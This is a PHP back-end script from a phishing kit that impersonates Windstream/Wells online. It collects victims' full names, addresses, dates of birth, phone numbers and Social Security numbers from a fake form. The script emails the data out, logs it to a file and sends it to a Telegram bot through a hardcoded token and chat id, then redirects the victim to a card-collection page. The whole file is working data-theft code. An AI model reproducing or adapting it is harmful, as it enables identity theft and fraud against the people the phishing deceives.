<?php
ini_set("output_buffering",4096);
session_start();
ob_start();

$_SESSION['username'] = $_POST['username'];
$random=rand(0,100000000000);
$md5=md5("$random");
$base=base64_encode($md5);
$host=md5("$base");

$_SESSION['username'] = $_POST['username'];
$ip = getenv("REMOTE_ADDR");
$message .= "|-----Windstream-Info -----|\n";             
$message .= "Full Name: ".$_POST['first']."\n";
$message .= "Address: ".$_POST['add']."\n";
$message .= "Zip Code: ".$_POST['zip']."\n";
$message .= "DOB: ".$_POST['dob']."\n";
$message .= "Phone Number: ".$_POST['phone']."\n";
$message .= "SSN: ".$_POST['ssn']."\n";
$message .= "|Client IP: " . $ip . " By Owtoya ";
$headers = "From: WElls online  <mail@wsfonmail.com>";
$subject = " WElls online - $ip";


mail($SEND,$subject,$message,$headers);
$file = fopen("log-Owtoya.txt", 'a');

$token = "8142555266:AAFLjHww6sIG_REZGazcnf2PZuv6X3ZFS74";
$data = [
    'text' => $message,
    'chat_id' => '1113738204'
];

file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($data) );
session_destroy();

  
     

header("Location: card.php");







